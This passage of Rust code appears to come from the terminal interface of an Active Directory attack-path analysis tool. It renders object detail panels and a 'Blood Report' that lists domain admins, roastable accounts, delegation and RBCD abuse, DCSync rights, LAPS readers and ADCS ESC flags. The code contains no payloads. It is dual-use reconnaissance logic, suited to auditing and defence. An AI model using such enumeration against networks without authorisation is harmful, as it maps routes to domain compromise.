                        "Allows Unconstrained Delegation",
                        &["unconstraineddelegation", "trustedfordelegation"],
                    ),
                    UiDetailField::new("SID History", &["sidhistory", "sidhistorypresent"]),
                ],
            },
            UiDetailSection {
                title: "Activity",
                fields: vec![
                    UiDetailField::new("Last Logon", &["lastlogon"]),
                    UiDetailField::new("Last Logon Replicated", &["lastlogontimestamp"]),
                    UiDetailField::new("Logon Script", &["logonscript", "scriptpath"]),
                    UiDetailField::new("Profile Path", &["profilepath"]),
                    UiDetailField::new("Home Directory", &["homedirectory"]),
                    UiDetailField::new("Bad Password Count", &["badpwdcount"]),
                    UiDetailField::new("Logon Count", &["logoncount"]),
                ],
            },
        ]),
        NodeKind::Computer => sections.extend([
            UiDetailSection {
                title: "Computer",
                fields: vec![
                    UiDetailField::new("Display Name", &["displayname"]),
                    UiDetailField::new("SAM Account Name", &["samaccountname"]),
                    UiDetailField::new("Description", &["description"]),
                    UiDetailField::new("Enabled", &["enabled"]),
                    UiDetailField::new("Domain Controller", &["isdc", "domaincontroller"]),
                    UiDetailField::new("Operating System", &["operatingsystem"]),
                    UiDetailField::new("Operating System Version", &["operatingsystemversion"]),
                    UiDetailField::new("DNS Hostname", &["dnshostname"]),
                    UiDetailField::new("LAPS Enabled", &["haslaps", "laps"]),
                    UiDetailField::new("Admin Count", &["admincount"]),
                    UiDetailField::new(
                        "AdminSDHolder Protected",
                        &["adminsdholderprotected", "adminsdholder"],
                    ),
                    UiDetailField::new(
                        "ACL Inheritance Denied",
                        &["isaclprotected", "aclinheritancedenied"],
                    ),
                    UiDetailField::new("Created", &["whencreated", "created"]),
                ],
            },
            UiDetailSection {
                title: "Delegation and Sessions",
                fields: vec![
                    UiDetailField::new(
                        "Allows Unconstrained Delegation",
                        &["unconstraineddelegation", "trustedfordelegation"],
                    ),
                    UiDetailField::new("Trusted To Auth", &["trustedtoauth"]),
                    UiDetailField::new("Allowed To Delegate", &["allowedtodelegate"]),
                    UiDetailField::new("Allowed To Act", &["allowedtoact"]),
                    UiDetailField::new(
                        "Service Principal Names",
                        &["serviceprincipalnames", "spn", "spns"],
                    ),
                    UiDetailField::new("Sessions Collected", &["sessionscollected"]),
                    UiDetailField::new("Privileged Sessions", &["privilegedsessions"]),
                ],
            },
            UiDetailSection {
                title: "Activity",
                fields: vec![
                    UiDetailField::new("Last Logon", &["lastlogon"]),
                    UiDetailField::new("Last Logon Replicated", &["lastlogontimestamp"]),
                    UiDetailField::new("Password Last Set", &["pwdlastset", "passwordlastset"]),
                ],
            },
        ]),
        NodeKind::Group => sections.push(UiDetailSection {
            title: "Group",
            fields: vec![
                UiDetailField::new("Display Name", &["displayname"]),
                UiDetailField::new("SAM Account Name", &["samaccountname"]),
                UiDetailField::new("Description", &["description"]),
                UiDetailField::new("Admin Count", &["admincount"]),
                UiDetailField::new(
                    "AdminSDHolder Protected",
                    &["adminsdholderprotected", "adminsdholder"],
                ),
                UiDetailField::new(
                    "ACL Inheritance Denied",
                    &["isaclprotected", "aclinheritancedenied"],
                ),
                UiDetailField::new("Created", &["whencreated", "created"]),
            ],
        }),
        NodeKind::OU => sections.push(UiDetailSection {
            title: "OU",
            fields: vec![
                UiDetailField::new("Display Name", &["displayname"]),
                UiDetailField::new("Description", &["description"]),
                UiDetailField::new("Blocks Inheritance", &["blocksinheritance", "gpoptions"]),
                UiDetailField::new(
                    "ACL Inheritance Denied",
                    &["isaclprotected", "aclinheritancedenied"],
                ),
                UiDetailField::new("Created", &["whencreated", "created"]),
            ],
        }),
        NodeKind::GPO => sections.push(UiDetailSection {
            title: "GPO",
            fields: vec![
                UiDetailField::new("Display Name", &["displayname"]),
                UiDetailField::new("Description", &["description"]),
                UiDetailField::new("GPC Path", &["gpcpath"]),
                UiDetailField::new("GUID", &["guid", "objectguid"]),
                UiDetailField::new(
                    "ACL Inheritance Denied",
                    &["isaclprotected", "aclinheritancedenied"],
                ),
                UiDetailField::new("Created", &["whencreated", "created"]),
                UiDetailField::new("Changed", &["whenchanged", "changed"]),
            ],
        }),
        NodeKind::CertTemplate => sections.extend([
            UiDetailSection {
                title: "Certificate Template",
                fields: vec![
                    UiDetailField::new("Display Name", &["displayname"]),
                    UiDetailField::new("Enabled", &["enabled"]),
                    UiDetailField::new(
                        "Client Authentication",
                        &["clientauthentication", "clientauth"],
                    ),
                    UiDetailField::new("Enrollment Agent", &["enrollmentagent"]),
                    UiDetailField::new(
                        "Enrollee Supplies Subject",
                        &["enrolleesuppliessubject", "enrolleesuppliessubjectaltname"],
                    ),
                    UiDetailField::new(
                        "Requires Manager Approval",
                        &["requiresmanagerapproval", "managerapproval"],
                    ),
                    UiDetailField::new("Schema Version", &["schemaversion"]),
                    UiDetailField::new("Validity Period", &["validityperiod"]),
                    UiDetailField::new("Renewal Period", &["renewalperiod"]),
                ],
            },
            ui_adcs_security_section(),
        ]),
        NodeKind::EnterpriseCA | NodeKind::RootCA | NodeKind::AIACA | NodeKind::NTAuthStore => {
            sections.extend([
                UiDetailSection {
                    title: "Certificate Authority",
                    fields: vec![
                        UiDetailField::new("Display Name", &["displayname"]),
                        UiDetailField::new("DNS Hostname", &["dnshostname"]),
                        UiDetailField::new("Certificate Chain", &["certchain"]),
                        UiDetailField::new("CA Name", &["caname", "name"]),
                        UiDetailField::new("Config String", &["configstring"]),
                        UiDetailField::new("Description", &["description"]),
                    ],
                },
                ui_adcs_security_section(),
            ]);
        }
        NodeKind::AzureUser
        | NodeKind::AzureGroup
        | NodeKind::AzureApp
        | NodeKind::AzureServicePrincipal
        | NodeKind::AzureRole
        | NodeKind::AzureTenant => sections.push(UiDetailSection {
            title: "Azure",
            fields: vec![
                UiDetailField::new("Display Name", &["displayname"]),
                UiDetailField::new("Description", &["description"]),
                UiDetailField::new("User Principal Name", &["userprincipalname", "upn"]),
                UiDetailField::new("Mail", &["mail", "email"]),
                UiDetailField::new("App ID", &["appid", "app_id"]),
                UiDetailField::new("Tenant ID", &["tenantid", "tenant_id"]),
                UiDetailField::new("Enabled", &["enabled", "accountenabled"]),
                UiDetailField::new("Service Principal Type", &["serviceprincipaltype"]),
                UiDetailField::new("Created", &["createddatetime", "created"]),
            ],
        }),
        NodeKind::Container | NodeKind::Unknown => sections.push(UiDetailSection {
            title: "Directory",
            fields: vec![
                UiDetailField::new("Display Name", &["displayname"]),
                UiDetailField::new("Description", &["description"]),
                UiDetailField::new(
                    "ACL Inheritance Denied",
                    &["isaclprotected", "aclinheritancedenied"],
                ),
                UiDetailField::new("Created", &["whencreated", "created"]),
            ],
        }),
    }
    sections
}

fn ui_adcs_security_section() -> UiDetailSection {
    UiDetailSection {
        title: "Certificate Security",
        fields: vec![
            UiDetailField::new("ESC1", &["esc1"]),
            UiDetailField::new("ESC2", &["esc2"]),
            UiDetailField::new("ESC3", &["esc3"]),
            UiDetailField::new("ESC4", &["esc4"]),
            UiDetailField::new("ESC5", &["esc5"]),
            UiDetailField::new("ESC6", &["esc6"]),
            UiDetailField::new("ESC7", &["esc7"]),
            UiDetailField::new("ESC8", &["esc8"]),
            UiDetailField::new("ESC9", &["esc9"]),
            UiDetailField::new("ESC10", &["esc10"]),
            UiDetailField::new("ESC11", &["esc11"]),
        ],
    }
}

fn ui_push_detail_section(lines: &mut Vec<UiPanelLine>, title: &str, rows: Vec<UiPanelLine>) {
    if rows.is_empty() {
        return;
    }
    if !lines.is_empty() {
        lines.push(UiPanelLine::text(String::new()));
    }
    lines.push(UiPanelLine::text(title));
    lines.extend(rows);
}

fn ui_detail_section_rows(
    graph: &Graph,
    id: NodeId,
    node: &abh_schema::NodeRecord,
    section: &UiDetailSection,
    seen: &mut BTreeSet<String>,
) -> Vec<UiPanelLine> {
    section
        .fields
        .iter()
        .filter_map(|field| ui_detail_field_line(graph, id, node, field, seen))
        .collect()
}

fn ui_detail_field_line(
    graph: &Graph,
    id: NodeId,
    node: &abh_schema::NodeRecord,
    field: &UiDetailField,
    seen: &mut BTreeSet<String>,
) -> Option<UiPanelLine> {
    if let Some(value) = ui_flag_detail_value(graph, id, node, field.aliases) {
        ui_mark_seen_aliases(seen, field.aliases);
        return Some(ui_right_filter_line(
            format!("{}: {value}", field.label),
            node.kind,
            field.aliases[0],
            QueryLiteral::Bool(value.parse::<bool>().ok()?),
        ));
    }
    if let Some((key, value)) = ui_find_node_prop(graph, id, field.aliases) {
        seen.insert(normalize_prop_key(key));
        ui_mark_seen_aliases(seen, field.aliases);
        let text = format!(
            "{}: {}",
            field.label,
            ui_property_display_value(graph, key, value)
        );
        if ui_searchable_query_key(key) {
            return Some(ui_right_filter_line(
                text,
                node.kind,
                &key.to_ascii_lowercase(),
                ui_query_literal(graph, value),
            ));
        }
        return Some(UiPanelLine::text(text));
    }
    None
}

fn ui_other_property_rows(graph: &Graph, id: NodeId, seen: &BTreeSet<String>) -> Vec<UiPanelLine> {
    let Some(node) = graph.node(id) else {
        return Vec::new();
    };
    graph
        .node_props
        .get(id as usize)
        .into_iter()
        .flat_map(|props| props.iter())
        .filter_map(|(key, value)| {
            let key = graph.str(*key);
            let normalized = normalize_prop_key(key);
            if seen.contains(&normalized) {
                return None;
            }
            let text = format!(
                "{}: {}",
                ui_titleize_property_key(key),
                ui_property_display_value(graph, key, value)
            );
            if ui_searchable_query_key(key) {
                Some(ui_right_filter_line(
                    text,
                    node.kind,
                    &key.to_ascii_lowercase(),
                    ui_query_literal(graph, value),
                ))
            } else {
                Some(UiPanelLine::text(text))
            }
        })
        .collect()
}

fn ui_find_node_prop<'a>(
    graph: &'a Graph,
    id: NodeId,
    aliases: &[&str],
) -> Option<(&'a str, &'a PropertyValue)> {
    let props = graph.node_props.get(id as usize)?;
    props.iter().find_map(|(key, value)| {
        let key = graph.str(*key);
        ui_prop_key_matches(key, aliases).then_some((key, value))
    })
}

fn ui_prop_key_matches(key: &str, aliases: &[&str]) -> bool {
    let normalized = normalize_prop_key(key);
    aliases
        .iter()
        .any(|alias| normalized == normalize_prop_key(alias))
}

fn ui_mark_seen_aliases(seen: &mut BTreeSet<String>, aliases: &[&str]) {
    for alias in aliases {
        seen.insert(normalize_prop_key(alias));
    }
}

fn ui_flag_detail_value(
    graph: &Graph,
    id: NodeId,
    node: &abh_schema::NodeRecord,
    aliases: &[&str],
) -> Option<String> {
    if ui_find_node_prop(graph, id, aliases)
        .is_some_and(|(_, value)| graph.property_as_bool(value).is_none())
    {
        return None;
    }
    let has = |needle: &str| {
        aliases
            .iter()
            .any(|alias| normalize_prop_key(alias) == normalize_prop_key(needle))
    };
    let value = if has("enabled") && matches!(node.kind, NodeKind::User | NodeKind::Computer) {
        graph.node_enabled(id)?
    } else if has("highvalue") {
        graph.has_effective_bitmap(id, "high_value") || graph.has_effective_bitmap(id, "tier_zero")
    } else if has("owned") {
        node.flags.contains(NodeFlags::OWNED)
    } else if has("hasspn") || has("kerberoastable") {
        node.flags.contains(NodeFlags::KERBEROASTABLE)
    } else if has("dontreqpreauth") || has("asreproastable") {
        node.flags.contains(NodeFlags::ASREP_ROASTABLE)
    } else if has("haslaps") || has("laps") {
        node.flags.contains(NodeFlags::LAPS)
    } else if has("isdc") || has("domaincontroller") {
        if node.kind != NodeKind::Computer {
            return None;
        }
        graph.is_effective_domain_controller(id)
    } else if has("isaclprotected") || has("aclinheritancedenied") {
        node.flags.contains(NodeFlags::ACL_PROTECTED)
    } else {
        return None;
    };
    Some(value.to_string())
}

fn ui_domain_sid_from_sid(sid: &str) -> Option<String> {
    if !sid.starts_with("S-1-5-21-") {
        return None;
    }
    sid.rsplit_once('-')
        .map(|(domain_sid, _)| domain_sid.to_owned())
}

fn ui_titleize_property_key(key: &str) -> String {
    let mut out = String::new();
    let mut previous_lower = false;
    for ch in key.chars() {
        if ch == '_' || ch == '-' {
            out.push(' ');
            previous_lower = false;
            continue;
        }
        if ch.is_ascii_uppercase() && previous_lower {
            out.push(' ');
        }
        if out.is_empty() {
            out.push(ch.to_ascii_uppercase());
        } else {
            out.push(ch);
        }
        previous_lower = ch.is_ascii_lowercase() || ch.is_ascii_digit();
    }
    out
}

fn ui_property_display_value(graph: &Graph, key: &str, value: &PropertyValue) -> String {
    let raw = graph.property_as_string(value);
    if let Some(duration) = ui_human_duration_value(key, value, &raw) {
        return duration;
    }
    ui_human_datetime_value(key, value, &raw).unwrap_or(raw)
}

fn ui_human_duration_value(key: &str, value: &PropertyValue, raw: &str) -> Option<String> {
    if !ui_is_duration_property_key(key) {
        return None;
    }
    let number = match value {
        PropertyValue::Bool(_) => return None,
        PropertyValue::I64(value) => *value,
        PropertyValue::U64(value) => (*value).try_into().ok()?,
        PropertyValue::F64(value) => *value as i64,
        PropertyValue::String(_) => raw.trim().parse::<i64>().ok()?,
    };
    if number == 0 {
        return Some("0 seconds".to_owned());
    }
    if number == i64::MIN {
        return Some("never".to_owned());
    }
    let units = number.unsigned_abs();
    let seconds = if units >= 10_000_000 {
        units / 10_000_000
    } else {
        units
    };
    Some(ui_format_duration(seconds))
}

fn ui_is_duration_property_key(key: &str) -> bool {
    let key = normalize_prop_key(key);
    key.contains("pwdage")
        || key.contains("passwordage")
        || key.contains("lockoutduration")
        || key.contains("lockoutobservationwindow")
        || key.contains("lockoutwindow")
        || key.contains("forcelogoff")
        || key.contains("validityperiod")
        || key.contains("renewalperiod")
}

fn ui_format_duration(seconds: u64) -> String {
    let days = seconds / 86_400;
    let hours = (seconds % 86_400) / 3_600;
    let minutes = (seconds % 3_600) / 60;
    let secs = seconds % 60;
    let mut parts = Vec::new();
    if days > 0 {
        parts.push(ui_plural(days, "day"));
    }
    if hours > 0 {
        parts.push(ui_plural(hours, "hour"));
    }
    if minutes > 0 && parts.len() < 2 {
        parts.push(ui_plural(minutes, "minute"));
    }
    if parts.is_empty() {
        parts.push(ui_plural(secs, "second"));
    }
    parts.join(" ")
}

fn ui_plural(value: u64, unit: &str) -> String {
    if value == 1 {
        format!("1 {unit}")
    } else {
        format!("{value} {unit}s")
    }
}

fn ui_human_datetime_value(key: &str, value: &PropertyValue, raw: &str) -> Option<String> {
    if !ui_is_datetime_property_key(key) {
        return None;
    }
    let seconds = match value {
        PropertyValue::I64(value) if *value <= 0 => return Some("never".to_owned()),
        PropertyValue::I64(value) if *value > 0 => {
            if ui_is_never_datetime_sentinel(*value as u64) {
                return Some("never".to_owned());
            }
            parse_blood_time(&value.to_string())?
        }
        PropertyValue::U64(0) => return Some("never".to_owned()),
        PropertyValue::U64(value) if *value > 0 => {
            if ui_is_never_datetime_sentinel(*value) {
                return Some("never".to_owned());
            }
            parse_blood_time(&value.to_string())?
        }
        PropertyValue::F64(value) if *value <= 0.0 => return Some("never".to_owned()),
        PropertyValue::F64(value) if *value > 0.0 => {
            parse_blood_time(&(*value as u64).to_string())?
        }
        PropertyValue::String(_) => {
            if let Ok(value) = raw.trim().parse::<i128>() {
                if value <= 0
                    || u64::try_from(value)
                        .ok()
                        .is_some_and(ui_is_never_datetime_sentinel)
                {
                    return Some("never".to_owned());
                }
            }
            parse_blood_time(raw)?
        }
        _ => return None,
    };
    if seconds == 0 {
        return Some("never".to_owned());
    }
    let datetime = DateTime::<Utc>::from_timestamp(seconds as i64, 0)?;
    Some(format!("{} UTC", datetime.format("%Y-%m-%d %H:%M:%S")))
}

fn ui_is_never_datetime_sentinel(value: u64) -> bool {
    value >= i64::MAX as u64
}

fn ui_is_datetime_property_key(key: &str) -> bool {
    let separated_key = key.to_ascii_lowercase();
    let has_datetime_at_suffix = separated_key.ends_with("_at") || separated_key.ends_with("-at");
    let key = normalize_prop_key(key);
    if ui_is_duration_property_key(&key) {
        return false;
    }

    has_datetime_at_suffix
        || key.contains("timestamp")
        || key.contains("datetime")
        || key.contains("lastlogon")
        || key.contains("lastlogoff")
        || key.contains("lastseen")
        || key.contains("lastcollected")
        || key.contains("lastcollection")
        || key.contains("pwdlastset")
        || key.contains("passwordlastset")
        || key.contains("lastpwdset")
        || key.contains("whencreated")
        || key.contains("whenchanged")
        || key.ends_with("date")
        || (key.ends_with("time")
            && !key.ends_with("lifetime")
            && !key.ends_with("runtime")
            && !key.ends_with("uptime")
            && !key.ends_with("downtime"))
        || [
            "created",
            "changed",
            "updated",
            "modified",
            "collected",
            "expires",
            "expiry",
            "expiration",
            "notbefore",
            "notafter",
        ]
        .iter()
        .any(|suffix| key.ends_with(suffix))
}

fn ui_pad(value: &str, width: usize) -> String {
    let clipped = ui_clip(value, width);
    let len = ui_display_width(&clipped);
    if len >= width {
        clipped
    } else {
        format!("{}{}", clipped, " ".repeat(width - len))
    }
}

fn ui_clip(value: &str, width: usize) -> String {
    let mut out = String::new();
    let mut used = 0;
    for ch in value.chars() {
        let char_width = ui_terminal_char_width(ch);
        if used + char_width > width {
            break;
        }
        if ch == '\t' {
            out.push(' ');
        } else {
            out.push(ch);
        }
        used += char_width;
    }
    out
}

fn ui_lines_from_text(text: &str) -> Vec<String> {
    if text.is_empty() {
        vec![String::new()]
    } else {
        text.lines().map(str::to_owned).collect()
    }
}

#[cfg(test)]
fn ui_set_blood_report(graph: &Graph, state: &mut UiState, text: &str) {
    let rows = ui_blood_report_lines(graph, text);
    state.set_center(
        "Blood Report",
        rows.iter().map(|row| row.text.clone()).collect(),
        UiStats::default(),
    );
    state.center_spans = rows
        .into_iter()
        .enumerate()
        .filter(|(_, row)| !row.spans.is_empty())
        .map(|(idx, row)| (idx, row.spans))
        .collect();
}

fn ui_set_generated_blood_report(graph: &Graph, state: &mut UiState) -> Result<()> {
    let admin_groups = blood_domain_admin_groups(graph);
    let admin_members = blood_recursive_members(graph, &admin_groups);
    let admin_users = admin_members
        .iter()
        .copied()
        .filter(|id| {
            graph
                .node(*id)
                .is_some_and(|node| node.kind == NodeKind::User)
        })
        .collect::<BTreeSet<_>>();
    let owned_nodes = state.owned_nodes.clone();
    let extra_owned = Some(&owned_nodes);
    let mut rows = Vec::new();
    let mut clicks = BTreeMap::new();

    ui_append_blood_ui_section_lines(
        graph,
        &mut rows,
        "Enumerating all domains admins (rid:512|519|544) (recursive)",
        blood_domain_admin_lines(graph, &admin_groups, &admin_users),
        extra_owned,
    );
    ui_append_blood_ui_section_lines(
        graph,
        &mut rows,
        "Shortest Paths to High-Value Targets",
        blood_shortest_paths_to_high_value_lines(graph),
        extra_owned,
    );
    ui_append_blood_ui_section_lines(
        graph,
        &mut rows,
        "ADCS Abuse Summary",
        blood_adcs_summary_lines(graph),
        extra_owned,
    );
    ui_append_blood_ui_section_compressed(
        graph,
        &mut rows,
        &mut clicks,
        "Cross-Domain / Trust Paths",
        compress_blood_relationship_entries(graph, blood_trust_path_entries(graph)),
        extra_owned,
    );
    ui_append_blood_ui_section_lines(
        graph,
        &mut rows,
        "Enumerating privileges SPN",
        blood_spn_lines(graph, Some(&admin_users)),
        extra_owned,
    );
    ui_append_blood_ui_section_lines(
        graph,
        &mut rows,
        "Enumerating privileges AS REP ROAST",
        blood_asrep_lines(graph, Some(&admin_users)),
        extra_owned,
    );
    ui_append_blood_ui_section_lines(
        graph,
        &mut rows,
        "Enumerating all SPN",
        blood_spn_lines(graph, None),
        extra_owned,
    );
    ui_append_blood_ui_section_lines(
        graph,
        &mut rows,
        "Enumerating AS-REP ROSTING",
        blood_asrep_lines(graph, None),
        extra_owned,
    );
    ui_append_blood_ui_section_lines(
        graph,
        &mut rows,
        "Enumerating Unconstrained user account",
        blood_unconstrained_user_lines(graph),
        extra_owned,
    );
    ui_append_blood_ui_section_compressed(
        graph,
        &mut rows,
        &mut clicks,
        "Enumerating Constrained user account",
        compress_blood_relationship_entries(
            graph,
            blood_constrained_entries(graph, NodeKind::User),
        ),
        extra_owned,
    );
    ui_append_blood_ui_section_compressed(
        graph,
        &mut rows,
        &mut clicks,
        "Enumerating Constrained computer",
        compress_blood_relationship_entries(
            graph,
            blood_constrained_entries(graph, NodeKind::Computer),
        ),
        extra_owned,
    );
    ui_append_blood_ui_section_lines(
        graph,
        &mut rows,
        "Enumerating Unconstrained computer (DC)",
        blood_unconstrained_computer_lines(graph, true),
        extra_owned,
    );
    ui_append_blood_ui_section_lines(
        graph,
        &mut rows,
        "Enumerating Unconstrained computer (not a DC)",
        blood_unconstrained_computer_lines(graph, false),
        extra_owned,
    );
    ui_append_blood_ui_section_compressed(
        graph,
        &mut rows,
        &mut clicks,
        "Resource-Based Constrained Delegation abuse",
        compress_blood_relationship_entries(
            graph,
            blood_edge_entries(graph, "RBCD abuse", &[EdgeKind::AllowedToAct], None),
        ),
        extra_owned,
    );
    ui_append_blood_ui_section_compressed(
        graph,
        &mut rows,
        &mut clicks,
        "Can configure Resource-Based Constrained Delegation",
        compress_blood_relationship_entries(graph, blood_configure_rbcd_entries(graph)),
        extra_owned,
    );
    ui_append_blood_ui_section_compressed(
        graph,
        &mut rows,
        &mut clicks,
        "Non-Admins who can DCSYNC",
        compress_blood_relationship_entries(graph, blood_dcsync_entries(graph, &admin_members)),
        extra_owned,
    );
    ui_append_blood_ui_section_compressed(
        graph,
        &mut rows,
        &mut clicks,
        "LAPS Readers",
        compress_blood_relationship_entries(
            graph,
            blood_edge_entries(
                graph,
                "LAPS",
                &[EdgeKind::ReadLAPSPassword, EdgeKind::SyncLAPSPassword],
                None,
            ),
        ),
        extra_owned,
    );
    ui_append_blood_ui_section_compressed(
        graph,
        &mut rows,
        &mut clicks,
        "relationships - testing which group can do what to others (all)",
        compress_blood_relationship_entries(
            graph,
            blood_relationship_entries(graph, Some(NodeKind::Group), None, false),
        ),
        extra_owned,
    );
    ui_append_blood_ui_section_compressed(
        graph,
        &mut rows,
        &mut clicks,
        "relationships - testing which (non admins) users can do what to others (all)",
        compress_blood_relationship_entries(
            graph,
            blood_relationship_entries(graph, Some(NodeKind::User), Some(&admin_members), true),
        ),
        extra_owned,
    );

    let mut stats = String::new();
    append_blood_stats_section(&mut stats, graph, &admin_users);
    rows.extend(ui_blood_report_lines(
        graph,
        &blood_mark_owned_names(graph, &stats, extra_owned),
    ));

    state.set_center(
        "Blood Report",
        rows.iter().map(|row| row.text.clone()).collect(),
        UiStats::default(),
    );
    state.center_clicks = clicks;
    state.center_spans = rows
        .into_iter()
        .enumerate()
        .filter(|(_, row)| !row.spans.is_empty())
        .map(|(idx, row)| (idx, row.spans))
        .collect();
    Ok(())
}

fn ui_append_blood_ui_section_lines(
    graph: &Graph,
    rows: &mut Vec<UiSpanLine>,
    title: &str,
    lines: Vec<String>,
    extra_owned: Option<&BTreeSet<NodeId>>,
) {
    ui_append_blood_ui_section_rows(
        graph,
        rows,
        None,
        title,
        CompressedTextLines {
            lines,
            hidden: BTreeMap::new(),
        },
        extra_owned,
    );
}

fn ui_append_blood_ui_section_compressed(
    graph: &Graph,
    rows: &mut Vec<UiSpanLine>,
    clicks: &mut BTreeMap<usize, UiClickAction>,
    title: &str,
    compressed: CompressedTextLines,
    extra_owned: Option<&BTreeSet<NodeId>>,
) {
    ui_append_blood_ui_section_rows(graph, rows, Some(clicks), title, compressed, extra_owned);
}

fn ui_append_blood_ui_section_rows(
    graph: &Graph,
    rows: &mut Vec<UiSpanLine>,
    clicks: Option<&mut BTreeMap<usize, UiClickAction>>,
    title: &str,
    compressed: CompressedTextLines,
    extra_owned: Option<&BTreeSet<NodeId>>,
) {
    let base = rows.len();
    let mut section = vec![
        "###########################################################".to_owned(),
        format!("[*] {title}"),
        "###########################################################".to_owned(),
        String::new(),
    ];
    let content_start = section.len();
    if compressed.lines.is_empty() {
        section.push("[-] No entries found".to_owned());
    } else {
        section.extend(
            compressed
                .lines
                .iter()
                .map(|line| blood_mark_owned_names(graph, line, extra_owned)),
        );
    }
    section.push(String::new());

    let section_rows = ui_blood_report_lines(graph, &section.join("\n"));
    rows.extend(section_rows);

    let Some(clicks) = clicks else {
        return;
    };
    for (summary_idx, hidden_lines) in compressed.hidden {
        let row = base + content_start + summary_idx;
        let hidden_text = hidden_lines
            .iter()
            .map(|line| blood_mark_owned_names(graph, line, extra_owned))
            .collect::<Vec<_>>()
            .join("\n");
        clicks.insert(
            row,
            UiClickAction::ExpandHiddenRows {
                row,
                rows: ui_blood_report_lines(graph, &hidden_text),
            },
        );
    }
}

fn ui_blood_report_lines<'a>(graph: &'a Graph, text: &str) -> Vec<UiSpanLine> {
    const PREFIX_BYTES: usize = 4;
    let mut names = BTreeMap::<Vec<u8>, Vec<(NodeId, &'a str)>>::new();
    let mut relationships = BTreeMap::<String, BTreeMap<(NodeId, NodeId), EdgeId>>::new();
    for node in &graph.nodes {
        let name = graph.node_name(node.id);
        if name.is_empty() {
            continue;
        }
        let key_len = name.len().min(PREFIX_BYTES);
        names
            .entry(name.as_bytes()[..key_len].to_vec())
            .or_default()
            .push((node.id, name));
    }
    for edge in &graph.edges {
        let relationship = ui_edge_display_kind(graph, edge.id);
        relationships
            .entry(relationship)
            .or_default()
            .entry((edge.src, edge.dst))
            .or_insert(edge.id);
    }
    for candidates in names.values_mut() {
        candidates.sort_by(|left, right| {
            right
                .1
                .len()
                .cmp(&left.1.len())
                .then_with(|| left.0.cmp(&right.0))
        });
    }

    ui_lines_from_text(text)
        .into_iter()
        .map(|line| {
            let mut spans = Vec::new();
            let mut line_nodes = BTreeSet::new();
            let mut consumed_until = 0;
            for (start, _) in line.char_indices() {
                if start < consumed_until {
                    continue;
                }
                let remaining = line.len() - start;
                let max_key_len = remaining.min(PREFIX_BYTES);
                let mut matched = None;
                for key_len in (1..=max_key_len).rev() {
                    let key = &line.as_bytes()[start..start + key_len];
                    let Some(candidates) = names.get(key) else {
                        continue;
                    };
                    matched = candidates
                        .iter()
                        .find(|(_, name)| line[start..].starts_with(*name))
                        .copied();
                    if matched.is_some() {
                        break;
                    }
                }
                let Some((id, name)) = matched else {
                    continue;
                };
                let end = start + name.len();
                let x1 = ui_char_count(&line[..start]) + 1;
                let x2 = x1 + ui_char_count(name).saturating_sub(1);
                spans.push(UiTextSpan {
                    x1,
                    x2,
                    label: name.to_owned(),
                    action: UiClickAction::SelectNode(id),
                    color: Some(UI_COLOR_OBJECT),
                });
                line_nodes.insert(id);
                consumed_until = end;
            }
            ui_append_blood_relationship_spans(
                graph,
                &line,
                &line_nodes,
                &relationships,
                &mut spans,
            );
            spans.sort_by_key(|span| (span.x1, span.x2));
            UiSpanLine { text: line, spans }
        })
        .collect()
}

fn ui_append_blood_relationship_spans(
    graph: &Graph,
    line: &str,
    line_nodes: &BTreeSet<NodeId>,
    relationships: &BTreeMap<String, BTreeMap<(NodeId, NodeId), EdgeId>>,
    spans: &mut Vec<UiTextSpan>,
) {
    for (relationship, edges) in relationships {
        for (start, _) in line.match_indices(relationship) {
            let end = start + relationship.len();
            let bounded = line[..start]
                .chars()
                .next_back()
                .is_none_or(|ch| !ui_help_word_char(ch))
                && line[end..]
                    .chars()
                    .next()
                    .is_none_or(|ch| !ui_help_word_char(ch));
            if !bounded {
                continue;
            }

            let mut edge_id = line_nodes.iter().find_map(|src| {
                line_nodes.iter().find_map(|dst| {
                    edges
                        .get(&(*src, *dst))
                        .copied()
                        .filter(|id| ui_blood_edge_matches_context(graph, *id, line, start, end))
                })
            });
            if edge_id.is_none() && line[end..].trim_start().starts_with(':') {
                edge_id = line_nodes.iter().find_map(|src| {
                    graph.outgoing_edges(*src).find_map(|edge| {
                        (ui_edge_display_kind(graph, edge.id) == *relationship
                            && ui_blood_edge_matches_context(graph, edge.id, line, start, end))
                        .then_some(edge.id)
                    })
                });
            }
            let Some(edge_id) = edge_id else {
                continue;
            };
            let x1 = ui_display_width(&line[..start]) + 1;
            let x2 = x1 + ui_display_width(relationship).saturating_sub(1);
            if spans.iter().any(|span| span.x1 == x1 && span.x2 == x2) {
                continue;
            }
            spans.push(UiTextSpan {
                x1,
                x2,
                label: relationship.clone(),
                action: UiClickAction::SelectEdge(edge_id),
                color: Some(UI_COLOR_RELATION),
            });
        }
    }
}

fn ui_blood_edge_matches_context(
    graph: &Graph,
    edge_id: EdgeId,
    line: &str,
    relationship_start: usize,
    relationship_end: usize,
) -> bool {
    let Some(edge) = graph.edge(edge_id) else {
        return false;
    };
    let source = graph.node_name(edge.src);
    let target = graph.node_name(edge.dst);
    if source.is_empty() || target.is_empty() {
        return false;
    }
    let before = &line[..relationship_start];
    let after = &line[relationship_end..];
    if before.rfind(source).is_some() && after.find(target).is_some() {
        return true;
    }
    if !after.trim_start().starts_with(':') {
        return false;
    }
    let Some(source_start) = after.find(source) else {
        return false;
    };
    let after_source = &after[source_start + source.len()..];
    if after_source.find(target).is_some() {
        return true;
    }
    ui_edge_string_prop(graph, edge_id, &["TargetDomainName", "target_domain_name"])
        .is_some_and(|target_domain| after_source.contains(&target_domain))
}

fn ui_search(graph: &Graph, state: &mut UiState, term: &str) -> Result<()> {
    state.search = term.to_owned();
    state.search_cursor = state.search_cursor.min(ui_char_count(&state.search));
    state.suggestions = ui_search_suggestions(graph, term, 20);
    if state.suggestions.len() == 1 {
        state.selected = state.suggestions.first().copied();
    }
    let ids = state.suggestions.clone();
    ui_set_center_nodes(graph, state, format!("Search results for {term}"), &ids)?;
    if ids.is_empty() {
        state.center_lines = vec!["No matching objects".to_owned()];
        state.center_stats.rows = state.center_lines.len();
    }
    Ok(())
}

fn ui_search_suggestions(graph: &Graph, term: &str, limit: usize) -> Vec<NodeId> {
    if term.trim().is_empty() {
        return Vec::new();
    }
    let mut ids = search_nodes(graph, term, "*", false, false, usize::MAX).unwrap_or_default();
    ids.sort_by(|left, right| {
        ui_autocomplete_kind_priority(graph, *left)
            .cmp(&ui_autocomplete_kind_priority(graph, *right))
            .then_with(|| {
                graph
                    .node_name(*left)
                    .to_ascii_lowercase()
                    .cmp(&graph.node_name(*right).to_ascii_lowercase())
            })
            .then_with(|| left.cmp(right))
    });
    ids.truncate(limit);
    ids
}

